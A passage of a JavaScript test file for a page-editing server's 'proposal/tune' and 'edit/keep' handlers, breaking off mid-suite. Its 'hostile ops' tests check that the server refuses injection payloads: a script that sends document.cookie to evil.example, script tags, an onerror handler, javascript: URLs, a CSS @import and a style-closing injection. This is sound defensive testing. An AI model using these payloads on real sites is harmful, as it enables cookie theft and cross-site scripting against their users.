/*
 * Copyright 2026 Adobe. All rights reserved.
 * This file is licensed to you under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License. You may obtain a copy
 * of the License at http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software distributed under
 * the License is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR REPRESENTATIONS
 * OF ANY KIND, either express or implied. See the License for the specific language
 * governing permissions and limitations under the License.
 */
// handle(): proposal/tune (a change tuned by hand) and edit/keep (edits made on the page), against an in-memory store.
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import { makeCtx, post, seedThread, stored, MODEL_OPS, TUNERS, THREADS_KEY, SITE_KEY, PID, URL_ATTEND } from './helpers.mjs';

const seeded = (opts = {}, more = {}) => makeCtx({ seed: { [THREADS_KEY]: [seedThread(opts)], ...(more.seed || {}) }, env: more.env || {} });
const star = (threads) => threads[0].entries.find((e) => e.id === 'e_star1');
const TUNED_STYLE = { op: 'style', css: '.ev-hero h1 { font-size: 80px; }' };
const tuneBody = (more = {}) => ({ threadId: 't_seed1', entryId: 'e_star1', tuners: [{ ...TUNERS()[0], value: 80 }], tuned: ['Title size 64 → 80 px'], ops: [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]], ...more });
// nothing written, and what is stored is byte for byte what it was
// (a wrong passcode that was tried is counted as an attempt of its caller: the one thing a refusal writes)
const untouched = (ctx, before) => { assert.deepEqual(ctx.store.puts.filter((k) => !k.startsWith('attempts:')), []); assert.equal(ctx.store.raw(THREADS_KEY), before); };
const siteRow = (id, more = {}) => ({ proposalId: id, threadId: 't_seed1', page: PID, pageUrl: URL_ATTEND, level: 'block', block: 'ev-hero', ops: MODEL_OPS(), note: 'Made the title bigger.', shown: true, at: '2026-11-10T10:00:01.000Z', ...more });

describe('proposal/tune', () => {
  test('the ops are replaced in place and Stardust\'s kept as base; the client\'s base is ignored', async () => {
    const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ base: [{ op: 'script', js: 'alert(1)' }] }));
    assert.equal(r.status, 200); const e = star(await stored(ctx)); assert.equal((await stored(ctx))[0].entries.length, 2, 'never a new entry');
    assert.equal(e.proposal.id, 'p_seed1'); assert.deepEqual(e.proposal.ops, [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]]); assert.deepEqual(e.proposal.base, MODEL_OPS());
    assert.equal(e.proposal.tuned, true); assert.equal(e.proposal.note, 'Made the title bigger. · tuned'); assert.deepEqual(e.tuned, ['Title size 64 → 80 px']); assert.equal(e.tuners[0].value, 80); assert.ok(e.updatedAt);
    assert.deepEqual(r.body.entry, e); assert.equal(r.body.thread.id, 't_seed1'); });
  test('a second tuning keeps the first base, and the note says tuned once', async () => {
    const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody());
    const again = { op: 'style', css: '.ev-hero h1 { font-size: 96px; }' }; const r = await post(ctx, 'proposal/tune', tuneBody({ ops: [again, MODEL_OPS()[2]], base: [again], tuned: ['Title size 64 → 96 px'] }));
    assert.equal(r.status, 200); const e = star(await stored(ctx)); assert.deepEqual(e.proposal.ops, [again, MODEL_OPS()[2]]); assert.deepEqual(e.proposal.base, MODEL_OPS()); assert.equal(e.proposal.note, 'Made the title bigger. · tuned'); });
  test('an op of the base passes again after it left the ops (back to Stardust\'s change)', async () => {
    const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE] }));
    const r = await post(ctx, 'proposal/tune', tuneBody({ ops: MODEL_OPS(), tuned: [] })); assert.equal(r.status, 200);
    const e = star(await stored(ctx)); assert.deepEqual(e.proposal.ops, MODEL_OPS()); assert.equal(e.proposal.tuned, false); assert.equal(e.proposal.note, 'Made the title bigger.'); });
  test('without ops only the tuner set is kept', async () => {
    const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ ops: undefined })); assert.equal(r.status, 200);
    const e = star(await stored(ctx)); assert.deepEqual(e.proposal.ops, MODEL_OPS()); assert.equal(e.proposal.base, undefined); assert.equal(e.tuners[0].value, 80); });
  const PROPS = ['font-size', 'line-height', 'letter-spacing', 'gap', 'padding-top', 'padding-bottom', 'margin-top', 'margin-bottom', 'width', 'max-width', 'height', 'opacity', 'font-weight', 'border-radius'];
  const setOf = (k) => Array.from({ length: k }, (_, i) => ({ selector: i < PROPS.length ? 'h1' : 'h2', property: PROPS[i % PROPS.length] })); // k different tuners (k up to 28)
  test('the tuner set goes through tunerList: 24 at most, bad ones out', async () => {
    const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ selector: 'h1', property: 'transform' }, { selector: 'h1 { }', property: 'gap' }, ...setOf(28)] }));
    const e = star(await stored(ctx)); assert.equal(e.tuners.length, 24); assert.equal(e.tuners[0].property, 'font-size'); });
  test('a set of 14, which was cut at 12 before, is kept whole', async () => { const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ tuners: setOf(14) })); assert.equal(star(await stored(ctx)).tuners.length, 14); });
  test('a set of 24 is kept whole; of a set of 25 the 25th is dropped', async () => {
    const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ tuners: setOf(24) })); assert.equal(star(await stored(ctx)).tuners.length, 24);
    const r = await post(ctx, 'proposal/tune', tuneBody({ tuners: setOf(25) })); assert.equal(r.status, 200); const e = star(await stored(ctx)); assert.equal(e.tuners.length, 24);
    assert.deepEqual([e.tuners[23].selector, e.tuners[23].property], ['h2', PROPS[9]]); assert.ok(!e.tuners.some((x) => x.selector === 'h2' && x.property === PROPS[10]), 'the 25th'); });
  test('by (where the hand last moved a tuner) is kept as page or card, and left out otherwise', async () => {
    const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ ...TUNERS()[0], value: 80, by: 'page' }, { selector: 'h1', property: 'gap', by: 'card' }, { selector: 'h1', property: 'opacity', by: 'elsewhere' }, { selector: 'h1', property: 'width' }] }));
    assert.equal(r.status, 200); assert.deepEqual(star(await stored(ctx)).tuners.map((x) => x.by), ['page', 'card', undefined, undefined]); assert.equal(r.body.entry.tuners[0].by, 'page'); });
  test('without learn nothing is written but the thread (no taste signal)', async () => {
    for (const learn of [undefined, false, 'true', 1, 'yes', {}]) { const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ ...TUNERS()[0], value: 80, from: 64 }], ...(learn === undefined ? {} : { learn }) }));
      assert.equal(r.status, 200); assert.deepEqual(ctx.store.puts.filter((k) => !k.startsWith('siteguard:')), [THREADS_KEY], JSON.stringify(learn)); assert.deepEqual(await ctx.store.list('taste:'), []); } });
  test('with learn: true the person\'s taste is written beside the thread', async () => { const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ ...TUNERS()[0], value: 80, from: 64 }], learn: true }));
    assert.equal(r.status, 200); const keys = await ctx.store.list('taste:'); assert.equal(keys.length, 1); const { signals } = await ctx.store.get(keys[0]); assert.deepEqual(signals.map((x) => [x.id, x.trait, x.source, x.page]), [['edit:e_star1:type:larger', 'type:larger', 'edit', PID]]); });
  test('with learn: true the answer and the stored thread are what they are without it', async () => {
    const a = seeded(), b = seeded(); const strip = (x) => JSON.parse(JSON.stringify(x, (k, v) => (k === 'updatedAt' ? undefined : v)));
    const ra = await post(a, 'proposal/tune', tuneBody()); const rb = await post(b, 'proposal/tune', tuneBody({ learn: true })); assert.equal(rb.status, 200);
    assert.deepEqual(strip(rb.body), strip(ra.body)); assert.deepEqual(strip(await stored(b)), strip(await stored(a))); assert.ok(!('learn' in star(await stored(b)))); });
  // a keyword as a tuner (kind choice, the new interface's "More to tune"): kept as any tuner is, and what the hand chose teaches taste
  test('a choice is kept with the set; a value off its list is dropped, the rest of the set kept; with learn its change is a signal where one reads it', async () => {
    const CASE = { kind: 'choice', label: 'Case', selector: '.ev-hero h1', property: 'text-transform', value: 'uppercase', from: 'none', by: 'card' }; const SHADOW = { kind: 'choice', label: 'Shadow', selector: '.ev-hero', property: 'box-shadow', value: 'none', from: 'rgba(0, 0, 0, 0.12) 0px 8px 24px 0px' };
    const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ ...TUNERS()[0], value: 80, from: 64 }, CASE, SHADOW, { kind: 'choice', label: 'Display', selector: '.ev-hero', property: 'display', value: 'contents' }, { kind: 'choice', label: 'Align', selector: '.ev-hero h1', property: 'text-align', value: 'center', from: 'start' }], learn: true }));
    assert.equal(r.status, 200); const e = star(await stored(ctx)); assert.deepEqual(e.tuners.map((t) => [t.property, t.kind || '', t.value]), [['font-size', '', 80], ['text-transform', 'choice', 'uppercase'], ['box-shadow', 'choice', 'none'], ['text-align', 'choice', 'center']]);
    assert.deepEqual(e.tuners[1], { label: 'Case', selector: '.ev-hero h1', property: 'text-transform', kind: 'choice', unit: '', min: 0, max: 0, step: 0, why: '', value: 'uppercase', from: 'none', by: 'card' });
    const { signals } = await ctx.store.get((await ctx.store.list('taste:'))[0]); assert.deepEqual(signals.map((x) => x.trait).sort(), ['case:upper', 'shadows:off', 'type:larger'], 'uppercase and a shadow taken off are read; an alignment teaches nothing today'); });
  test('a set of choices of which none can be kept is refused, the set as it was: a property every object has, a value off the list; nothing is thrown', async () => {
    for (const tuners of [[{ kind: 'choice', selector: 'h1', property: 'constructor', value: 'x' }], JSON.parse('[{"kind":"choice","label":"Odd","selector":"h1","property":"__proto__","value":"x"}]'), [{ kind: 'choice', selector: 'h1', property: 'constructor' }, { kind: 'choice', selector: 'h1', property: 'toString', from: 'x' }], [{ kind: 'choice', label: 'Display', selector: '.ev-hero', property: 'display', value: 'contents' }]]) {
      const ctx = seeded(); const before = star(await stored(ctx)).tuners; const r = await post(ctx, 'proposal/tune', tuneBody({ tuners })); assert.equal(r.status, 400, JSON.stringify(tuners)); assert.match(r.body.error, /^No tuner for .+: not one of the choices a tuner offers\.$/); assert.deepEqual(star(await stored(ctx)).tuners, before, 'the set is as it was'); }
    // beside a tuner that is kept, the odd one is dropped and the set kept, as a value off the list is
    const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ ...TUNERS()[0], value: 80, from: 64 }, { kind: 'choice', selector: 'h1', property: 'constructor', value: 'x' }] })); assert.equal(r.status, 200); assert.deepEqual(star(await stored(ctx)).tuners.map((t) => t.property), ['font-size']);
    // a list with no choice in it that keeps nothing retires the set, as before
    const gone = seeded(); assert.equal((await post(gone, 'proposal/tune', tuneBody({ tuners: [{ label: 'Font', selector: 'h1', property: 'font-family' }] }))).status, 200); assert.equal('tuners' in star(await stored(gone)), false); });
  test('tuned lines: 12 at most, 120 characters each', async () => {
    const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ tuned: Array.from({ length: 20 }, () => 'x'.repeat(300)) })); const e = star(await stored(ctx)); assert.equal(e.tuned.length, 12); assert.equal(e.tuned[0].length, 120); });

  describe('an empty tuner list retires the set', () => {
    for (const tuners of [[], undefined, [{ selector: 'h1', property: 'transform' }]]) test(`tuners: ${JSON.stringify(tuners)}`, async () => {
      const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody()); const r = await post(ctx, 'proposal/tune', tuneBody({ tuners, ops: [{ op: 'style', css: 'x{}' }] }));
      assert.equal(r.status, 200); const e = star(await stored(ctx)); assert.ok(!('tuners' in e)); assert.ok(!('tuned' in e)); assert.ok(!('tuners' in r.body.entry));
      assert.deepEqual(e.proposal.ops, [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]], 'the change itself stays as it was'); assert.deepEqual(e.proposal.base, MODEL_OPS()); }); });

  describe('a tuners-only entry', () => {
    test('gets a fresh pt… proposal the first time a tuner moves', async () => {
      const ctx = seeded({ proposal: false }); const r = await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE], proposalId: 'ptk3x9a2' })); assert.equal(r.status, 200);
      const e = star(await stored(ctx)); assert.deepEqual(e.proposal, { id: 'ptk3x9a2', ops: [TUNED_STYLE], base: [], note: 'Tuned by hand · tuned', kind: 'tuned', shown: true, tuned: true }); });
    for (const proposalId of [undefined, '', 'p_seed1', 'pt', 'ptab', 'PTABCDEF', 'pt-abcd', 'peabcdef', `pt${'a'.repeat(25)}`, { id: 'ptabcdef' }]) test(`a bad id is refused: ${JSON.stringify(proposalId)}`, async () => {
      const ctx = seeded({ proposal: false }); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE], proposalId }));
      assert.equal(r.status, 400); assert.match(r.body.error, /needs its id/); untouched(ctx, before); });
    test('holds nothing yet: a script is refused', async () => { const ctx = seeded({ proposal: false }); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'proposal/tune', tuneBody({ proposalId: 'ptk3x9a2' })); assert.equal(r.status, 400); untouched(ctx, before); });
    test('the next tuning edits that proposal, whatever id is sent', async () => {
      const ctx = seeded({ proposal: false }); await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE], proposalId: 'ptk3x9a2' }));
      const next = { op: 'style', css: 'h1{font-size:90px}' }; await post(ctx, 'proposal/tune', tuneBody({ ops: [next], proposalId: 'ptother99' }));
      const e = star(await stored(ctx)); assert.equal(e.proposal.id, 'ptk3x9a2'); assert.deepEqual(e.proposal.ops, [next]); assert.deepEqual(e.proposal.base, []); });
    test('a set that tunes an earlier answer\'s change (tunes) edits that proposal', async () => {
      const t = seedThread({ tuners: false }); t.entries.push({ id: 'e_star2', author: 'stardust', text: 'Tune the size below.', at: '2026-11-10T10:01:00.000Z', tuners: TUNERS(), tunes: 'p_seed1' });
      const ctx = makeCtx({ seed: { [THREADS_KEY]: [t] } }); const r = await post(ctx, 'proposal/tune', tuneBody({ entryId: 'e_star2' })); assert.equal(r.status, 200);
      const [th] = await stored(ctx); assert.deepEqual(star([th]).proposal.ops, [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]]); assert.deepEqual(star([th]).proposal.base, MODEL_OPS()); assert.ok(!th.entries[2].proposal); assert.equal(th.entries[2].tuners[0].value, 80); });
  });

  // the new interface marks the entry that holds a set made by hand (thread/add keeps the kind it is given); the server reads it as any answer
  describe('an entry of kind hand', () => {
    const hand = () => { const t = seedThread({ proposal: false, tuners: false }); t.entries = [{ id: 'e_hand1', author: 'stardust', kind: 'hand', text: 'Edited on the page.', at: '2026-11-10T10:00:00.000Z' }]; return makeCtx({ seed: { [THREADS_KEY]: [t] } }); };
    const body = (more = {}) => tuneBody({ entryId: 'e_hand1', tuners: [{ ...TUNERS()[0], value: 80, by: 'page' }], ops: [TUNED_STYLE], proposalId: 'ptk3x9a2', ...more });
    test('takes a set: the set and its pt… change are stored, and the kind stays', async () => {
      const ctx = hand(); const r = await post(ctx, 'proposal/tune', body()); assert.equal(r.status, 200); const [t] = await stored(ctx); assert.equal(t.entries.length, 1, 'never a new entry'); const e = t.entries[0];
      assert.equal(e.kind, 'hand'); assert.equal(e.text, 'Edited on the page.'); assert.deepEqual(e.tuners, [{ ...TUNERS()[0], why: '', value: 80, by: 'page' }]); assert.deepEqual(e.tuned, ['Title size 64 → 80 px']);
      assert.deepEqual(e.proposal, { id: 'ptk3x9a2', ops: [TUNED_STYLE], base: [], note: 'Tuned by hand · tuned', kind: 'tuned', shown: true, tuned: true }); assert.deepEqual(r.body.entry, e); });
    test('words typed on the page and a picture dropped, with by', async () => {
      const ctx = hand(); const r = await post(ctx, 'proposal/tune', body({ tuners: [{ kind: 'text', selector: '.ev-hero h1', value: 'New words', from: 'Old words', by: 'page' }, { kind: 'image', selector: '.ev-hero img', value: './media_2.jpg', from: './media_1.jpg', by: 'page' }], ops: [{ op: 'content', target: '.ev-hero h1', html: 'New words' }, { op: 'attr', target: '.ev-hero img', set: { src: './media_2.jpg' } }] }));
      assert.equal(r.status, 200, JSON.stringify(r.body)); const e = (await stored(ctx))[0].entries[0]; assert.deepEqual(e.tuners.map((x) => [x.kind, x.by]), [['text', 'page'], ['image', 'page']]); assert.equal(e.proposal.kind, 'tuned'); });
    test('the next keep edits the same change, and a set of 24 fits', async () => {
      const ctx = hand(); await post(ctx, 'proposal/tune', body()); const r = await post(ctx, 'proposal/tune', body({ tuners: setOf(25), proposalId: 'ptother99' })); assert.equal(r.status, 200);
      const e = (await stored(ctx))[0].entries[0]; assert.equal(e.proposal.id, 'ptk3x9a2'); assert.equal(e.tuners.length, 24); assert.equal(e.kind, 'hand'); });
  });

  describe('which entry', () => {
    test('a Stardust entry without tuners may take a set made on the page', async () => { const ctx = seeded({ tuners: false }); const r = await post(ctx, 'proposal/tune', tuneBody({ tuners: [{ kind: 'text', selector: '.ev-hero h1', value: 'New words', from: 'Old words' }], ops: [...MODEL_OPS(), { op: 'content', target: '.ev-hero h1', html: 'New words' }] })); assert.equal(r.status, 200); assert.equal(star(await stored(ctx)).tuners[0].kind, 'text'); });
    test('the designer\'s entry has no tuners: 404', async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'proposal/tune', tuneBody({ entryId: 'e_des1' })); assert.equal(r.status, 404); untouched(ctx, before); });
    test('no such entry, no such thread: 404', async () => { const ctx = seeded(); assert.equal((await post(ctx, 'proposal/tune', tuneBody({ entryId: 'e_none' }))).status, 404); assert.equal((await post(ctx, 'proposal/tune', tuneBody({ threadId: 't_none' }))).status, 404); assert.deepEqual(ctx.store.puts, []); });
    test('no page: 404', async () => { const ctx = seeded(); const r = await post(ctx, 'proposal/tune', tuneBody({ url: '' })); assert.equal(r.status, 404); assert.deepEqual(ctx.store.puts, []); });
    test('the designer\'s space has its own threads', async () => {
      const ctx = makeCtx({ seed: { [THREADS_KEY]: [seedThread()], [`${THREADS_KEY}:space1234`]: [seedThread()] } }); const before = ctx.store.raw(THREADS_KEY);
      const r = await post(ctx, 'proposal/tune', tuneBody({ space: 'space1234' })); assert.equal(r.status, 200); assert.equal(ctx.store.raw(THREADS_KEY), before); assert.deepEqual(star(await stored(ctx, `${THREADS_KEY}:space1234`)).proposal.base, MODEL_OPS()); });
  });

  describe('a block reach updates the site\'s list', () => {
    const reach = { level: 'block', block: 'ev-hero' };
    test('the change\'s row gets the tuned ops and note; the others stay', async () => {
      const other = siteRow('p_other', { threadId: 't_x', note: 'Other' }); const ctx = seeded({ reach }, { seed: { [SITE_KEY]: [other, siteRow('p_seed1')] } });
      const r = await post(ctx, 'proposal/tune', tuneBody()); assert.equal(r.status, 200); const list = await stored(ctx, SITE_KEY); assert.equal(list.length, 2); assert.deepEqual(list[0], other);
      assert.deepEqual(list[1], siteRow('p_seed1', { ops: [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]], note: 'Made the title bigger. · tuned' })); });
    test('a row that is missing is added', async () => {
      const ctx = seeded({ reach }); await post(ctx, 'proposal/tune', tuneBody()); const list = await stored(ctx, SITE_KEY); assert.equal(list.length, 1);
      const { at, ...row } = list[0]; assert.ok(at); assert.deepEqual(row, { proposalId: 'p_seed1', threadId: 't_seed1', page: PID, pageUrl: URL_ATTEND, level: 'block', block: 'ev-hero', ops: [TUNED_STYLE, MODEL_OPS()[1], MODEL_OPS()[2]], note: 'Made the title bigger. · tuned', shown: true }); });
    test('a hidden change is added as hidden', async () => { const t = seedThread({ reach }); t.entries[1].proposal.shown = false; const ctx = makeCtx({ seed: { [THREADS_KEY]: [t] } }); await post(ctx, 'proposal/tune', tuneBody()); assert.equal((await stored(ctx, SITE_KEY))[0].shown, false); });
    test('a fresh pt… proposal takes the reach it is sent, and its row', async () => {
      const ctx = seeded({ proposal: false }); await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE], proposalId: 'ptk3x9a2', reach: { level: 'style' } }));
      assert.deepEqual(star(await stored(ctx)).proposal.reach, { level: 'style', block: null }); const list = await stored(ctx, SITE_KEY); assert.equal(list.length, 1); assert.equal(list[0].proposalId, 'ptk3x9a2'); assert.equal(list[0].level, 'style'); assert.deepEqual(list[0].ops, [TUNED_STYLE]); });
    test('a reach that is not one (a block without a name, another level) is none', async () => {
      for (const bad of [{ level: 'block' }, { level: 'block', block: 'Ev Hero!' }, { level: 'element' }, 'block']) { const ctx = seeded({ proposal: false }); await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE], proposalId: 'ptk3x9a2', reach: bad })); assert.ok(!('reach' in star(await stored(ctx)).proposal)); assert.equal(await stored(ctx, SITE_KEY), null); } });
    test('an existing proposal keeps its own reach: the one sent is ignored', async () => { const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ reach })); assert.ok(!('reach' in star(await stored(ctx)).proposal)); assert.equal(await stored(ctx, SITE_KEY), null); });
    test('a version branch keeps its own list', async () => { const url = 'https://sl-warmer--demo--example.aem.page/attend'; const pid = 'u_sl_warmer_demo_example_aem_page_attend';
      const ctx = makeCtx({ seed: { [`threads:${pid}`]: [seedThread({ reach })] } }); const r = await post(ctx, 'proposal/tune', tuneBody({ url })); assert.equal(r.status, 200); assert.equal((await stored(ctx, `${SITE_KEY}@sl-warmer`)).length, 1); assert.equal(await stored(ctx, SITE_KEY), null); });
  });

  describe('hostile ops: 400, and the stored thread is unchanged', () => {
    const hostile = { 'a new script': { op: 'script', js: 'fetch("//evil.example/?c=" + document.cookie)' }, 'a new insert': { op: 'insert', parent: 'body', position: 'beforeend', html: '<p>x</p>' }, 'a new move': { op: 'move', target: 'h1', parent: 'footer', position: 'beforeend' },
      'Stardust\'s script, edited': { ...MODEL_OPS()[2], js: `${MODEL_OPS()[2].js}; alert(1)` }, 'words with a script': { op: 'content', target: 'h1', html: '<script>alert(1)</script>' }, 'words with a handler': { op: 'content', target: 'h1', html: '<img src=x onerror=alert(1)>' }, 'a javascript: link': { op: 'content', target: 'h1', html: '<a href="javascript:alert(1)">x</a>' },
      'an href': { op: 'attr', target: 'a', set: { href: 'https://evil.example/' } }, 'a javascript: src': { op: 'attr', target: 'img', set: { src: 'javascript:alert(1)' } }, 'css with @import': { op: 'style', css: '@import url(//evil.example/x.css);' }, 'css that closes the style': { op: 'style', css: '</style><script>alert(1)</script>' }, 'a selector with a rule': { op: 'content', target: 'h1 { } body', html: 'x' }, 'not an op': 'style' };
    for (const [name, op] of Object.entries(hostile)) test(name, async () => { const ctx = seeded({ reach: { level: 'block', block: 'ev-hero' } }, { seed: { [SITE_KEY]: [siteRow('p_seed1')] } }); const before = ctx.store.raw(THREADS_KEY), site = ctx.store.raw(SITE_KEY);
      const r = await post(ctx, 'proposal/tune', tuneBody({ ops: [TUNED_STYLE, op] })); assert.equal(r.status, 400); assert.ok(r.body.error); untouched(ctx, before); assert.equal(ctx.store.raw(SITE_KEY), site); });
    test('more than 200 ops', async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'proposal/tune', tuneBody({ ops: Array(201).fill(TUNED_STYLE) })); assert.equal(r.status, 400); assert.match(r.body.error, /too many/); untouched(ctx, before); });
    test('an oversized change', async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const big = { op: 'style', css: 'a'.repeat(110000) }; const r = await post(ctx, 'proposal/tune', tuneBody({ ops: [big, big, big, big] })); assert.equal(r.status, 400); assert.match(r.body.error, /too large/); untouched(ctx, before); });
    test('after a refusal the same change still tunes', async () => { const ctx = seeded(); await post(ctx, 'proposal/tune', tuneBody({ ops: [{ op: 'script', js: '1' }] })); const r = await post(ctx, 'proposal/tune', tuneBody()); assert.equal(r.status, 200); assert.deepEqual(star(await stored(ctx)).proposal.base, MODEL_OPS()); });
  });

  describe('the passcode (env.SL_CODE)', () => {
    const env = { SL_CODE: 'demo-2026' };
    for (const code of [undefined, '', 'wrong', 'demo-2027', 'demo-2026 ', 'DEMO-2026', ['demo-2026'], 12345678]) test(`code ${JSON.stringify(code)}: 401, nothing written`, async () => { const ctx = seeded({}, { env }); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'proposal/tune', tuneBody({ code })); assert.equal(r.status, 401); assert.equal(r.body.error, 'passcode'); untouched(ctx, before); });
    test('the right code passes', async () => { const ctx = seeded({}, { env }); const r = await post(ctx, 'proposal/tune', tuneBody({ code: 'demo-2026' })); assert.equal(r.status, 200); assert.deepEqual(star(await stored(ctx)).proposal.base, MODEL_OPS()); });
    test('no SL_CODE: no code needed', async () => { const ctx = seeded(); assert.equal((await post(ctx, 'proposal/tune', tuneBody())).status, 200); });
    test('the passcode is asked before the thread is looked up', async () => { const ctx = seeded({}, { env }); assert.equal((await post(ctx, 'proposal/tune', tuneBody({ threadId: 't_none' }))).status, 401); });
  });
});

describe('edit/keep', () => {
  const STYLE = { op: 'style', css: '.ev-hero h1 { letter-spacing: 2px; }' }; const WORDS = { op: 'content', target: '.ev-hero h1', html: 'See you in <em>Los Angeles</em>' };
  const keepBody = (more = {}) => ({ threadId: 't_seed1', entryId: 'edk3x9a2', proposalId: 'pek3x9a2', lines: ['Title: letter spacing 2 px', 'Title: words'], ops: [STYLE, WORDS], edits: 3, live: true, ...more });
  const edit = (threads) => threads[0].entries.find((e) => e.id === 'edk3x9a2');

  test('a stretch of edits becomes one entry with its proposal, under the ids sent', async () => {
    const ctx = seeded(); const r = await post(ctx, 'edit/keep', keepBody()); assert.equal(r.status, 200); const threads = await stored(ctx); assert.equal(threads[0].entries.length, 3); const e = edit(threads);
    assert.equal(e.author, 'designer'); assert.equal(e.text, 'Title: letter spacing 2 px\nTitle: words'); assert.deepEqual(e.edit, { lines: ['Title: letter spacing 2 px', 'Title: words'], edits: 3, live: true });
    assert.deepEqual(e.proposal, { id: 'pek3x9a2', ops: [STYLE, WORDS], note: 'Edited on the page: Title: letter spacing 2 px; Title: words', kind: 'edit', shown: true }); assert.deepEqual(r.body.entry, e); assert.deepEqual(star(threads).proposal.ops, MODEL_OPS(), 'the other entries are not touched'); });
  test('the next keep updates the entry in place and keeps whether it is shown', async () => {
    const ctx = seeded(); await post(ctx, 'edit/keep', keepBody()); const threads = await stored(ctx); edit(threads).proposal.shown = false; await ctx.store.put(THREADS_KEY, threads);
    const r = await post(ctx, 'edit/keep', keepBody({ ops: [STYLE], lines: ['Title: letter spacing 2 px'], edits: 0, live: false })); assert.equal(r.status, 200); const after = await stored(ctx); assert.equal(after[0].entries.length, 3);
    const e = edit(after); assert.deepEqual(e.proposal.ops, [STYLE]); assert.equal(e.proposal.shown, false); assert.deepEqual(e.edit, { lines: ['Title: letter spacing 2 px'], edits: 1, live: false }); });
  test('no lines: a plain text; lines are cut (40 lines, 160 characters)', async () => {
    const ctx = seeded(); await post(ctx, 'edit/keep', keepBody({ lines: undefined })); assert.equal(edit(await stored(ctx)).text, 'Edited on the page');
    await post(ctx, 'edit/keep', keepBody({ lines: Array.from({ length: 50 }, () => 'x'.repeat(200)) })); const e = edit(await stored(ctx)); assert.equal(e.edit.lines.length, 40); assert.equal(e.edit.lines[0].length, 160); });
  test('ops the entry already holds pass as they are', async () => {
    const t = seedThread(); const held = { op: 'insert', parent: '.ev-hero', position: 'beforeend', html: '<hr>' }; t.entries.push({ id: 'edk3x9a2', author: 'designer', at: '2026-11-10T10:02:00.000Z', text: 'x', proposal: { id: 'pek3x9a2', ops: [held], kind: 'edit', shown: true } });
    const ctx = makeCtx({ seed: { [THREADS_KEY]: [t] } }); const r = await post(ctx, 'edit/keep', keepBody({ ops: [held, STYLE] })); assert.equal(r.status, 200); assert.deepEqual(edit(await stored(ctx)).proposal.ops, [held, STYLE]); });
  test('Stardust\'s ops are not held for an edit: its script is refused there', async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'edit/keep', keepBody({ ops: [MODEL_OPS()[2]] })); assert.equal(r.status, 400); untouched(ctx, before); });

  describe('ids', () => {
    for (const [entryId, proposalId] of [[undefined, 'pek3x9a2'], ['edk3x9a2', undefined], ['e_star1', 'pek3x9a2'], ['edk3x9a2', 'p_seed1'], ['edk3x9a2', 'ptk3x9a2'], ['ed', 'pe'], ['edabc', 'peabc'], ['EDK3X9A2', 'pek3x9a2'], ['ed-k3x9a2', 'pek3x9a2'], [`ed${'a'.repeat(25)}`, 'pek3x9a2']])
      test(`refused: ${JSON.stringify(entryId)} / ${JSON.stringify(proposalId)}`, async () => { const ctx = seeded(); const before = ctx.store.raw(THREADS_KEY); const r = await post(ctx, 'edit/keep', keepBody({ entryId, proposalId })); assert.equal(r.status, 400); assert.match(r.body.error, /needs its ids/); untouched(ctx, before); });
    test('no such thread: 404; no page: 404', async () => { const ctx = seeded(); assert.equal((await post(ctx, 'edit/keep', keepBody({ threadId: 't_none' }))).status, 404); assert.equal((await post(ctx, 'edit/keep', keepBody({ url: '' }))).status, 404); assert.deepEqual(ctx.store.puts, []); });
  });

  describe('no ops left removes the entry', () => {
    for (const ops of [[], undefined, 'none']) test(`ops: ${JSON.stringify(ops)}`, async () => {
      const ctx = seeded(); await post(ctx, 'edit/keep', keepBody({ reach: { level: 'block', block: 'ev-hero' } })); assert.equal((await stored(ctx, SITE_KEY)).length, 1);
      const r = await post(ctx, 'edit/keep', keepBody({ ops })); assert.equal(r.status, 200); assert.equal(r.body.entry, null); const threads = await stored(ctx); assert.equal(threads[0].entries.length, 2); assert.equal(edit(threads), undefined); assert.deepEqual(await stored(ctx, SITE_KEY), [], 'and its row leaves the site\'s list'); });
    test('an entry that never was: still fine', async () => { const ctx = seeded(); const r = await post(ctx, 'edit/keep', keepBody({ ops: [] })); assert.equal(r.status, 200); assert.equal((await stored(ctx))[0].entries.length, 2); });
  });

  describe('reach', () => {
    test('a block reach puts the edit in the site\'s list; the other rows stay', async () => {
